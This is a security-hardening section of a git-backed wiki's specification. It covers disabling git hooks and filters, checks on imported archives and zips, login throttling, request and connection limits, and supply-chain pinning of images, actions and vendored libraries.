
Every git Zonewiki runs, on any repository (the wiki's, a staged or imported one), has `core.hooksPath=/dev/null`, `core.fsmonitor=false`, `commit.gpgSign=false`, `tag.gpgSign=false`, `log.showSignature=false` and `hook.<event>.enabled=false` for every event of git's hook list (`hookEvents`) in its environment (`basePairs` in `go/internal/gitrepo`), given after a caller's own environment so that none drops them.
`GIT_NO_LAZY_FETCH=1` there too (`baseEnv`): in a partial clone git would fetch an object it lacks from the remote the config names, by a program the config names (`remote.<name>.uploadpack`, `core.sshCommand`, an `ext::` address); Zonewiki fetches only by a `git fetch` of its own (`TestNoLazyFetch`). A git without the fixes of 2.43.4 doesn't know the variable.
`core.hooksPath` reaches only a hook folder; a config-based hook (`hook.<name>.event` and `hook.<name>.command`, git 2.54+, in the repository's config, the user's or the system's) runs under it, and only its event's `enabled=false` (git 2.55+) stops it.
git has no key for all events, so each is named, also those no command of Zonewiki's runs today; a git without config-based hooks (2.53 and earlier, as the tools image's 2.43) ignores the keys.
Git 2.54 has config-based hooks but not `hook.<event>.enabled`: Zonewiki refuses to start with it (`gitrepo.CheckHooks`, where the store looks for git), and with a git whose version it can't read.
The list is git 2.56's (`hookEventsGit`); an event a newer git adds would run, so `TestHookEventsGuard` fails on a git newer than that until the list is checked against its `hook.c` and hook documentation; at run time a newer git isn't refused.
So a hook, in the repository's `hooks/` folder, one its config names or a config-based one, an fsmonitor command and a `gpg.program`, whoever put them there (a host's hook, an archive's, hooks `git init` copied from `init.templateDir`), run no command as Zonewiki's user.
A caller can't turn one back on: a `GIT_CONFIG_PARAMETERS` in its `Repo.Env` or `Call.Env` is left out, and a `-c` or `--config-env` naming one of the keys, or any key of the `hook` section, is refused before git runs (`settingInArgs`).
What no fixed key turns off, a filter driver (`filter.<name>.clean` and `smudge`, named by any driver name in `.gitattributes` or `info/attributes`) and the other keys that name a command, rests on no config but the wiki's and the host's own (`~/.gitconfig`, the system's) reaching git: an import never unpacks the archive's (An imported archive, below), and Zonewiki takes up no folder's `.git` but the wiki's own.
A `.gitattributes` in the files can still name a driver the host's config defines, so each repository Zonewiki makes or takes a history into (an import's, an adopted space's, a made space's, the format switch's, one a start makes, an export's copy) is told before its first add or checkout to store files byte for byte (`KeepFilesAsStored`); where that can't be written, nothing is added to it or checked out.
That is the line `* -filter !working-tree-encoding -text !eol -ident` (`gitrepo.AsStoredAttributes`) in its own `.git/info/attributes`, which wins over every `.gitattributes`, their macros, `core.attributesFile` and `core.autocrlf`.
A repository made before Zonewiki wrote that line doesn't get it at a start: there a committed `.gitattributes` still acts.
In a wiki kept in a repository per space, that means a store's folder whose `.git` is on `.zone/repos`, the list of the repositories Zonewiki made (with a space, at the start, `--init` for the `main/` it made in the same run, never one it found there, the format's switch, an import, an adopt); a `.git` at any other folder opens no store: a space the settings list there is closed, every write refused, and the log names `zonewiki space adopt`; what the list trusts, a listed folder's `.git` replaced by hand too, is said in Each space is its own repository, above.
Adopting a repository never runs git in it or on it and writes nothing there, whatever its `.git/config` says (filters and `core.worktree` are never read): the objects are copied, never linked, and the branch's commits laid out in a repository of their own, without the folder's config, hooks, `info/` or index (`MakeSkeleton` in `go/internal/adopt`), and fetched from there into one Zonewiki makes, so none of these reaches a git Zonewiki runs. SOURCE is opened once, the checks and the copy both read the folder that was opened (`os.Root`), and so one swapped for a link meanwhile, itself or a folder on its way, gives nobody another's repository. That one is put on `.zone/repos` and renamed into the space's place under the settings lock, and the space's file is written last: until then no one reads the space, and no other of its name is made. A second run finishes only its own source's: Zonewiki's commit must still be the last there and lie on the source's head, and the files there must be that commit's, none more (an ignored one too), changed or missing, since the space's members would read them (`Store.AdoptedHead`).
Tests: `TestRunSkipsHooksAndFsmonitor`, `TestSyncRunSkipsHooksAndFsmonitor`, `TestStreamSkipsHooks`, `TestRunSignsNothing`, `TestEnvConfigParametersDontWin`, `TestArgsCantSetTheSettings`, `TestBaseEnvCountMatchesPairs`, `TestRunSkipsConfigHooks`, `TestHookEventsGuard` and `TestHooksVersionGuard` in `go/internal/gitrepo`, `TestLoadWikiRefusesGit254` in `go/internal/store` (the config-based hooks' test skips on a git without them, as the tools image's 2.43), `TestAdoptStageNeverRunsFolderConfig` and `TestAdoptStageConfigOnlyZonewiki` in `go`, `test_dry_run_runs_no_folder_config` in `tests/test_adopt.py`, `tests/test_git_hooks.py`.

### An imported archive

`zonewiki import` makes a wiki from a file anyone may have made: the hosted Zonewiki imports what its customers upload (Moving a wiki in `docs/spec/deployment.md`).
A git repository says what git runs (hooks, `core.fsmonitor`, filters, aliases) and where else it reads (alternates), and a tar says where its files go (names, links).
So the import uses neither as it comes:

- **Of the archive, only the history, the settings file and the users' own files are written out**: the repository's objects and refs, `.zone/config`, and `.zone/watch/<user>.json` and `.zone/seen/<user>.json`.
  Its git config, hooks, `info/attributes`, alternates and work tree are never unpacked (`wikiarchive.Read`).
  Its list of repositories (`.zone/archive.json`, format 2) is checked once all is unpacked: a history in a folder it doesn't name, a key not as written or twice, a folder it names with no history, or a list that can't be read refuse the archive; an archive holds one repository per space, each at a store's place (`main`, a made space's name, `~/<user>/<space>`), and a user's folder only for a user the archive's settings list, otherwise it is refused, writing nothing.
  An archive of an older wiki (one repository at the top), and one whose list of repositories can't be read or says another format, is refused before anything is fetched (An import in `docs/spec/deployment.md`).
  The import writes `.zone/repos` for the histories it fetched.
- **Only files and folders**: a link or a device where one of those should be, a name that leads out of the archive (`..`, a leading `/`), a backslash or a control character in a name, a file named twice, a name that is both a file and a folder, refuse the whole archive.
  These checks are made in one unpacking (`wikiarchive.Unpack`) whatever the archive's format, a tar's or a zip's, which only gives the entries (a zip's links are in its mode bits, its names must be UTF-8, and the bytes counted are those written, never the size its header states).
- **The history is fetched** into a repository the import makes, with git checking every object (`transfer.fsckObjects`); the files are checked out of that, links in the history as plain files (`core.symlinks=false`).
  A `.gitattributes` in the history is a file like any other: it changes no file's bytes and runs no filter (`KeepFilesAsStored`, set in each repository before its checkout), the host's git config's neither; each file is written as it is stored, in its encoding and with its line ends.
  So no hook of the archive's runs, at the import or at any commit Zonewiki makes afterwards, and nothing in the wiki's folder points out of it.
- **A size is kept**: with `--max-size`, unpacking stops past it, and the files a history would check out are counted before they are, at the size they are stored, which is the size they are written with; so neither a tar nor a compressed history fills the disk.
- **The settings file** goes through the parser and the checks a start uses; one that fails them is refused.
  The settings that are a host's are left out, and with `--users-only` all but the users, the groups and how the wiki reads:
  an archive can't say which hosts the wiki answers to, what its pages may load, who may sign up, or that it has no login.
  What it does say is who its users and admins are, with their password hashes: an imported wiki is its archive's maker's, as it would be had they made it there.
- **A user's file is never copied**: what a user watches, has read and wants mailed is read out of the archive's file (at most 1 MB) into what Zonewiki keeps there, and written anew, for a user the imported settings name.
  A watch is only ever a name asked of the permission model when its news is looked for, so one of a page its user can't see, or of no page, tells nothing; a kind of mail goes out only to a confirmed address and only if it is one of that user's to have (`mails`).
- **Nothing else of the archive's `.zone/`** is taken: no session key (which would let its maker sign sessions), no OAuth grants, no links.

An export is as confidential as the wiki it came from: it holds every user's private pages and the password hashes, whoever runs the command (the wiki's folder is theirs to read anyway).
There is no export or import of a whole wiki in the browser or over MCP.
Tests: `tests/test_transfer.py`, `go/transferrepos_test.go`, `go/transferattributes_test.go`, `go/internal/wikiarchive/wikiarchive_test.go`, `go/internal/wikiarchive/repos_test.go`, `go/internal/wikiarchive/unpack_test.go`.

### An uploaded zip of notes

Import pages (Importing pages in `docs/spec/editor.md`) takes a zip anyone who may write uploads in the browser, and its notes become pages.
The zip and what it holds are untrusted, so:

- **It is unpacked by the same checks** (`wikiarchive.Unpack`, above): every name, kept or not, stays inside the folder unpacked into; links and devices are never written; a file twice, a name both a file and a folder, a name that isn't UTF-8 refuse the whole zip.
  A vault's `.obsidian/`, `.trash/` and `.git/` are never written out, so no git config or hook of the zip's is ever on disk.
- **Its sizes are capped**: the zip itself by upload-max (its body by upload-max and 64 KB for the form, on `Content-Length` before it is read, and counted as it is written), what it unpacks to by four times upload-max and by the room storage-max leaves (what waits in `.zone/` isn't counted by storage-max, so it is held to it on arrival), its entries by 20,000.
- **It waits where no route reaches**: in `.zone/imports/<random id>/`, out of git and out of an export, the zip deleted as soon as it is unpacked; only its uploader's requests find it (`UploadedBy` in `go/internal/access/access.go`; another's id is 404, as one that isn't there), and it is gone after an hour, at Cancel, at the uploader's next upload, and at a start (The waiting import in `docs/spec/editor.md`).
- **What it writes goes through the wiki's rules**: the folder is checked as a page's is (`checkImportFolder`: a place the uploader may write, not there yet), every page's path by `SafePath`, every file's name as an upload's, the whole write is one operation under the page lock (`ImportOp`, `writesPages`), and a note can't become a folder's guide (Guides are their owners' to write, above).
  The pages are markdown like any other: rendered under the page policy, their raw HTML defused.
- **The routes are closed to viewers and visitors** (not in `viewerWrites`, `visitorRoutes`), and the Origin check holds for the upload, Import and Cancel as for every POST.

Tests: `tests/test_import.py`, the probes in `tests/test_places.py` and `tests/test_roles.py`, `go/internal/wiki/imports_test.go`.

## Throttling

Wrong passwords and wrong MCP tokens are throttled per client, and counted for each account a try was for (`Throttle`, in memory).
The account is the user the login form names, by user name or confirmed mail address (one count for both; an address that is no user's counts with what isn't a user name, as one account `?`), or whose password Change password, Connect an assistant and OAuth's Allow ask for; `""` for what names no one (the wiki's one password, a token, a code, a link).

| Rule | Numbers |
|------|---------|
| Free tries for an account | 5 failures in a row |
| Then each try waits | 1 minute, doubling up to an hour (429; the login page says how long, `/mcp` sends `Retry-After`) |
| One account, guessed from one client | 33 guesses in the first day (`TestGuessesInADay`) |
| A client's total over all accounts | Past 20, every try waits as above; drops by one an hour |
| Many names, guessed from one client | 49 guesses in the first day, one an hour after |
| Forgotten | An account's count a day after its last wrong try, a client's total once it is down to none (`Throttle.Failed` sweeps them); all at a restart |

A success clears that account's count and no other, so signing in as oneself between guesses at someone else's password forgets none of them.
The client's total is never cleared by a success.
There is no count of an account over all clients: anyone anywhere could then lock its user out, an admin too.
Secrets are compared as bytes (`SameSecret`), so non-ASCII passwords work.

### The counts

Each with the same numbers (`NewThrottle`):

| Count | What it counts |
|-------|----------------|
| The password's (`loginThrottle`) | The login page, Change password, a token made on Connect an assistant, Allow on OAuth's consent page |
| The token's (`mcpThrottle`) | `/mcp`, the file routes with a token or an upload ticket, OAuth's `/oauth/token` |
| The welcome links' (`welcomeThrottle`) | A link that doesn't work (`/welcome/<token>`); a user name the sign-up link's form refuses, counted under that link |
| The space names' (`spaceNameThrottle`) | A new space refused because its name is or was one, by client and user (**New space** on `/spaces`; not a private space's); a space made clears it, another refusal doesn't count (A space's name in `docs/spec/users.md`) |
| The problem reports' (`reportThrottle`) | Each report given to the mail, sent or not, by user and not by client; one refused before doesn't count (Reporting a problem in `docs/spec/navigation.md`) |

So an assistant's mistakes don't lock its user's browser out.
Sign-up has caps of its own: 5 mails a client and 50 in all an hour (Sign-up in `docs/spec/users.md`).

### A few password checks at a time

A check, and a new password's hash, is 600,000 rounds of PBKDF2 on a core.
They run on at most half the cores at once, wiki-wide (`keySlots`, at least one).
So clients guessing from many addresses, each with its free tries, can't keep every core busy.
A try past the bound waits its turn, briefly, rather than fail.

A client's tries are also checked one at a time (`Throttle.Try`: the wait, the check and the count as one step).
Otherwise tries sent at once would all be let in before the first counts as a failure, and a hundred connections would be a hundred guesses per wait.

### Who the client is

The client (`clientKey`) is the remote address, an IPv6 address by its /64 (`network`).
A client has that whole network to take addresses from, and each would otherwise have tries of its own.

**Behind a trusted proxy** (`trusted-proxies` in the settings file; unset: loopback), the client is the last `X-Forwarded-For` entry that isn't itself a trusted proxy: the one the proxy appended.
Entries before it are the client's to make up.
Every `X-Forwarded-For` line counts, in the order they came, as one list: a proxy that adds a line of its own (HAProxy's `forwardfor`) leaves the client's line first, which alone would let a client name a new address with every guess.
It is taken by its address alone (`forwardedAddr`):

- a port with it (`203.0.113.9:4711`, `[2001:db8::1]:4711`) is dropped, as it would make each connection a client of its own;
- an entry that is no address (`unknown`) counts as the hop that appended it, not as the entry before it, which the client wrote.

Anyone else's `X-Forwarded-For` is ignored.
A client on the LAN reaches Zonewiki without a proxy, and could otherwise send a new one with every guess and never be throttled.

**On a Unix socket** (`--addr unix:PATH`, A Unix socket in `docs/spec/deployment.md`) the peer is the proxy, whatever `trusted-proxies` says (`OnSocket`).
It has no address for the setting to name, and only what is on the machine and may reach the socket's path connects there.
Without the header it counts as `127.0.0.1`.

**An untrusted proxy**: a peer on a private network that sends the header without being trusted (likely a proxy in a container network, `172.17.0.1`) is named once in the log, with the `config set trusted-proxies` that trusts it.
Until then its clients count as one.

**Idle exit**: a Zonewiki that exits when idle (`ZONE_IDLE_EXIT`, Started by systemd in `docs/spec/deployment.md`) stays up while the password's or the token's count remembers a wrong try (`Throttle.Remembers`), so neither is lost to an exit.
The other counts are forgotten by an exit. For the problem reports' that is by decision: staying up a day for each report would cost a hosted wiki more than a few reports sooner.

## Limits

| What | Limit | Section |
|------|-------|---------|
| A request's body | 16 MB; an upload, a zip to import, 100 MB or `upload-max` | Request bodies |
| What the wiki holds | `storage-max` | Storage limit in `docs/spec/users.md` |
| A search query | 500 characters, 32 words, 8 looked for as typos | Search queries |
| Connections | 100 at a time; a stalled one closed after 10 s (headers) or 60 s | Slow clients |

### Request bodies

Request bodies are capped (`checks`), so one request can't fill the server's memory or disk:

- at most 16 MB (`bodyMax`: a page, a task, an MCP call);
- an upload (`/api/upload`) 100 MB, or the settings' `upload-max` (`Settings.UploadLimit`; reloaded with them, so a change needs no restart).
- a zip of notes to import (`POST /import`) `upload-max` and 64 KB for the form's other fields (`ImportFormMax`), its zip itself `upload-max` (An uploaded zip of notes, above).

A body over it is refused with 413 (`Too large: at most 16 MB`, the size as `FormatSize` writes it) on its `Content-Length`, before it is read.
A zip to import over it is let through unread instead (its body empty, the request marked `importTooBigKey`), past the setup gate and sign-in as any request, for `importUpload` to answer with the form and why (413): what was chosen in the form is lost with the body.
Go answers it without reading the rest, and closes the connection, so a browser still sending may show a reset instead; the form checks the zip's size as it is chosen (`js/importform.js`), so a browser sends one that big only without JavaScript.
One sent without a length (chunked) is cut at the limit (`http.MaxBytesReader`, `tooLarge`), and the routes that read whole bodies (the page writes, `/mcp`, the preview, the tasks API) answer that with 413 too.
What the whole wiki may hold is `storage-max` (Storage limit in `docs/spec/users.md`).

### Search queries

A search costs what a few words do (A query is a few words in `docs/spec/search.md`):

- a query is cut at 500 characters;
- it ranks by at most 32 distinct words;
- only 8 of those that match nothing are looked for as typos, each among every word of the index;
- with semantic search the tokenizer stops at the model's 512 tokens and costs n log n in a word's length.

Without these limits one GET of `/api/search` as long as an address may be (a megabyte, which a public wiki's visitor reaches) would keep a processor busy for hours, as there is no limit on the time a route takes (Slow clients, below).

### Slow clients

A client that stands still doesn't hold a connection (`noStalls` in `go/internal/web/stalls.go`, around every route).
Zonewiki serves at most 100 connections at a time (`limitListener`), so a hundred clients that sent half a request and then nothing, or asked for a large file and never read it, would otherwise take all of them.

| What | Time |
|------|------|
| A request's headers | 10 s (`ReadHeaderTimeout`) |
| A connection between requests | 60 s (`IdleTimeout`) |
| Each read of a request's body, each write of a response | 60 s (`stallTime`; `steadyBody`, `steadyWriter`, a deadline set anew each time) |
| A body a route never reads | 60 s from the request's start |
| A form's first field, which names its page's user | 60 s in all (`pageNamed`, by `readWithin`), then lifted (`readAsItComes`): the rest takes as long as it takes; 408 past it |
| A problem report's form, in all | 5 minutes from its turn (`reportBodyWait`, by `readWithin`); a user's reports go one at a time, and one that waited 5 minutes for its turn is refused (408, as a slow one) |

One that gets nowhere fails, and the connection is closed.
There is no other limit on a whole request (but for a clone's, `gitBodyWait`): a large upload or download over a slow line takes as long as it takes, while it moves.
Nor is there one on what a route does between reading and answering (a search, a git command).

This ends stalled connections, the forgotten and the careless.
A client that sends a byte a minute on a hundred connections still holds them: on a wiki open to the internet, that is the reverse proxy's to limit.
Tests: `go/internal/web/stalls_test.go`.

## Supply chain

### No secrets in the repo

`.env` (tokens, password) is gitignored.
A pre-commit hook (`.githooks/pre-commit`, gitleaks) refuses a commit with a secret in it, and CI's **leaks** job scans every commit (`./run.sh leaks`; Secret scanning in `docs/spec/testing.md`).

### Code scanning

On GitHub, CodeQL reads Zonewiki's Go, its browser code, its scripts and the workflows for flaws (`.github/workflows/codeql.yml`): on every push to main and pull request, and once a week.
Its findings are under the repository's **Security** tab, **Code scanning**.

CodeQL follows a request's value to where it is used (a file opened, a redirect sent, HTML written) and reports the way unless something it knows as a check lies on it.
Zonewiki's checks are its own functions, which CodeQL can't judge, so two files tell it:

| File | Says |
|------|------|
| `.github/codeql/extensions/zone-go/models.yml` | Which functions make a value safe, and for what: `SafePath`, `UploadPath`, `UploadName`, `PlaceOf`, `mdtext.ToSlug`, a list's folder and an archive's month for a path, `renderMd` for HTML, `isLocalPath` for a redirect |
| `.github/codeql/codeql-config.yml` | What is not scanned: `tests/`, whose test doubles read as flaws and ship nowhere |

A row in the models stops CodeQL from looking behind that function, so only one that really checks or cleans goes there, never one that trusts its caller.
A new check gets a row when its alerts show it is needed; a renamed one takes its row along (the test fails for a row without its function).

Some checks can't be said this way, and their alerts are dismissed by hand on GitHub, each with its reason:
a name looked up in the settings or compared with a list of known ones,
a check inside the function that is the check (`SafePath` asks the file system about the path it judges),
and browser code, whose functions the models don't reach.

It is a workflow of its own because GitHub's default setup reads neither file from the repository; default setup stays off in the repository's settings, or GitHub refuses the workflow's results.
Test: `test_codeql_is_told_of_checks_that_exist` in `tests/test_image.py`.

### CI runs no stranger's code with the host's engine

Forgejo's runner gives its jobs the host engine's socket, which is root on the host, and the image job pushes with the registry's token from there (Forgejo's runner in `docs/spec/deployment.md`).
So a pull request from another repository (a fork) runs no job there.
The checks run only for a push, a run started by hand, or a pull request from a branch of the repository itself (`if:` in `.forgejo/workflows/ci.yml`), and the jobs after them need them.

That holds for the workflow as this repository has it.
A fork's pull request brings its own: Forgejo runs a `pull_request` from the workflow files in the pull request, so a stranger can take the `if:` out, or add a job.
What stops them is Forgejo's, not the file's:
it runs no workflow of a fork's pull request until someone with write access approves it on the pull request (each time, unless **Approve always** trusts its author), and it gives such a run no secret (`REGISTRY_TOKEN`, `PUBLISH_KEY`, `PUBLISH_CHECK` are empty) and a token that only reads.
So approving a fork's run gives its code the runner's host: approve none from someone you wouldn't give it to, never **Approve always** a stranger, and read what it runs (its workflows, `run.sh`, the tests) first.

GitHub's runners are machines of their own per job, and a pull request's job gets no secret and a token that only reads, so the same checks run there for every pull request.
Test: `test_forgejo_runs_no_forks_code` in `tests/test_image.py`.

### What builds Zonewiki is named by hash

A tag is a name its publisher, or whoever took over their account, can move to other content.
The CI that follows it builds and pushes the image every NAS pulls, with the registry's token.
So what builds Zonewiki is named by hash:

- **the base images by digest**, each the tag's multi-arch index: `ARG UBUNTU=ubuntu:26.04@sha256:…` in the `Containerfile`, used by its three stages; the Playwright image in `Containerfile.tools`; the job container `docker:…-cli@sha256:…` in `.forgejo/workflows/ci.yml`;
- **every CI action by its commit**, in every workflow: `uses: actions/checkout@<40 hex> # v4.4.0`;
- **Go, gitleaks, ast-grep and the model**, by version and SHA-256 (Pins and vendored libraries, below);
  **gopls**, which only reads the code in the tools image, by version, built there with its Go and its modules checked by Go's checksum database;
  **ESLint and TypeScript** (its type check alone), which only read the browser's code in the tools image, by `tests/eslint/package-lock.json` (each package's version and hash, installed with `npm ci --ignore-scripts`).
  Nothing else runs the model: the binary does, in Go (Running the model in `docs/spec/search.md`), so no runtime or native library is downloaded, linked or loaded.

Two things are not.
On GitHub `docker/setup-buildx-action` (pinned by its commit) starts BuildKit from the `moby/buildkit` image by its tag (`buildx-stable-1`, its default).
So the builder of the published image is named by tag, not by hash.
And the tools image (which builds the release binaries) takes git from the git-core PPA (Launchpad's `~git-core/ppa`, a third party's), its newest at each uncached build, unpinned: Ubuntu's git is 2.43, without the config-based hooks whose turning off the tests check (they need 2.55 or later, and the build fails on an older one).
The PPA is trusted through its signing key, kept in the repo (`git-core-ppa.asc`) and checked against its fingerprint in `Containerfile.tools` before apt trusts it; its packages are not named by version or hash.

The release binaries are built in the tools image with its pinned Go (Release binaries in `docs/spec/deployment.md`), and their sums are published beside them (`SHA256SUMS`).
The job attaches them with the runner's own `gh`, GitHub's tool on GitHub's runner image, which no workflow pins, rather than with another party's action.

A pin doesn't follow updates.
Bump the base images' digests now and then (the `Docker-Content-Digest` of the registry's manifest for the tag, or `skopeo inspect`), and an action's commit with its version comment.
Test: `test_base_images_and_ci_actions_are_pinned_by_hash` in `tests/test_image.py`.

### Pins and vendored libraries

Read this before adding or updating a dependency, a vendored library, the model or a pin (Dependencies in `AGENTS.md` is the short form).

`go/go.mod`: `github.com/yuin/goldmark` (markdown), `golang.org/x/text` (search's case folding and NFKD), `golang.org/x/sys` (system calls Go's own `syscall` lacks: Linux's statx, which tells a mount apart for an adopt and for a space deleted for good, a rename that replaces nothing, and an adopt's look at a folder it holds open).
Beside them the SQLite store's driver, `modernc.org/sqlite` (SQLite in Go, no cgo), with the modules it needs and `modernc.org/libc` at the version the driver's own `go.mod` names: only a build with the tag `sqlitestore` links them, so the released binaries are the same bytes as without them in `go.mod`.
`scripts/released-modules.sh` fails a release binary (and `./run.sh test`'s plain build) whose `go version -m` names a module but goldmark, x/text and x/sys; the notices in `THIRD_PARTY_LICENSES` are for those three.
Nothing else; add a dependency only when it clearly pays for itself.
**Everything is pinned to an exact version** but the tools image's git (What builds Zonewiki is named by hash, above) (`go.sum` checks the modules; the Containerfiles pin Go, gitleaks, ast-grep and the model by version and SHA-256, and gopls by version, its modules checked by Go's checksum database; `tests/test_image.py` checks that they agree): to update,
raise a version,
run `./run.sh test` and `./run.sh e2e`,
and commit the new pins.
**What Zonewiki ships keeps its license notices**: a new or updated Go module a release links (not the SQLite driver's, above), Go release or model changes `THIRD_PARTY_LICENSES`, a new vendored library brings its `LICENSE`; `tests/test_image.py` checks.
The binary carries them all (`zonewiki licenses` prints them).

- `highlight.js` 11.9.0 is vendored in `public/vendor/highlight/`, committed as downloaded: no CDN, no npm.
  Pages load nothing from other hosts.
  To update it, replace the three files with a newer release's.
  Likewise gemoji 4.1.0's `db/emoji.json` (and its LICENSE) in `public/vendor/gemoji/`, fetched by the browser only when emoji completion first opens.
  KaTeX 0.19.0 and Mermaid 12.3.0 likewise,
  from their npm packages (`dist/`): KaTeX's `katex.min.js`,
  `katex.min.css` and `fonts/*.woff2` (browsers take the woff2 the CSS names first) in `public/vendor/katex/`,
  Mermaid's `mermaid.min.js` (the one-file build that sets `window.mermaid`) in `public/vendor/mermaid/`,
  each with its LICENSE;
  a page loads them only when it has math or a diagram (`js/figures.js`).
  They are committed raw, so they stay readable and greppable; the release builds (the `Containerfile`'s build stage, `./run.sh binaries`) pack a copy of `public/` with `scripts/pack-vendor.sh`, which replaces each `.js`/`.css` under `vendor/` over 100 KB with `name.gz` (`gzip -9n`): a binary 4 MB smaller, served as kept to a browser that takes gzip and unpacked to one that doesn't, at the same URL (`go/internal/web/static.go`); `run.sh` swaps the packed files in with `go build -overlay`, so the checkout is never changed, and a plain `go build` embeds the raw files (`tests/test_image.py` checks the packing);
  To update, replace those files with a newer release's and run `./run.sh e2e` (`tests/e2e/test_figures.py`); for Mermaid also `python3 docs/licenses/mermaid_notices.py VERSION`, and check the licenses of what it now bundles.
- Tiptap 3.35.2, the visual editor's library, is the one vendored library bundled rather than downloaded: `public/vendor/tiptap/tiptap.js`, with Tiptap's `LICENSE` and the notices of every package in it (`THIRD_PARTY_LICENSES`).
  `scripts/tiptap-bundle/build.sh` makes it from `package.json` (exact versions) and `package-lock.json` (every package by its SHA-512): `npm ci --ignore-scripts` in a temp folder outside the repo, so no package's install script runs, then esbuild, whose banner names the versions.
  It patches one line of `@tiptap/extension-list` (an ordered item's `contentIndent` forgot the `.`, so a code block in an item gained a space at every save), and the build fails if that line is no longer there.
  It runs only to update the library, never in a build: raise the versions in `package.json`, regenerate the lock (`npm install --package-lock-only --ignore-scripts` there), run `build.sh`, read the license diff, run `./run.sh e2e` (the visual editor's tests and its round trips), and commit the lock and the output; `tests/test_image.py` checks the banner against `package.json` and that every lock entry has an exact version and a hash.
- Semantic search's model is run by the binary itself (`go/internal/encoder`: its network in Go, no runtime, no cgo; Running the model in `docs/spec/search.md`),
  on Go's `simd` package, an experiment of Go 1.27: both Containerfiles build with `GOEXPERIMENT=simd` (`tests/test_image.py` checks),
  and a build without it has the same arithmetic in plain loops, many times slower (`kernels_plain.go`; `./run.sh test` tests both).
  A Go update may change `simd`: the package's tests and `./run.sh retrieval` say whether the vectors stayed.
  With `ZONE_SEMANTIC_SEARCH` on at build time the image has the model in `/opt/zonewiki-model` (the `Containerfile`'s `semantic` stage, its own layer); elsewhere it is downloaded on first use.
- The tests' Python packages (`tests/requirements.txt`: pytest, pytest-xdist, Playwright, werkzeug), pinned too, live only in the tools image;
  so do ESLint and TypeScript, which read the browser's code (`tests/eslint/`: their versions in `package.json`, every package's hash in `package-lock.json`, their rules in `eslint.config.mjs` and `tsconfig.json`).
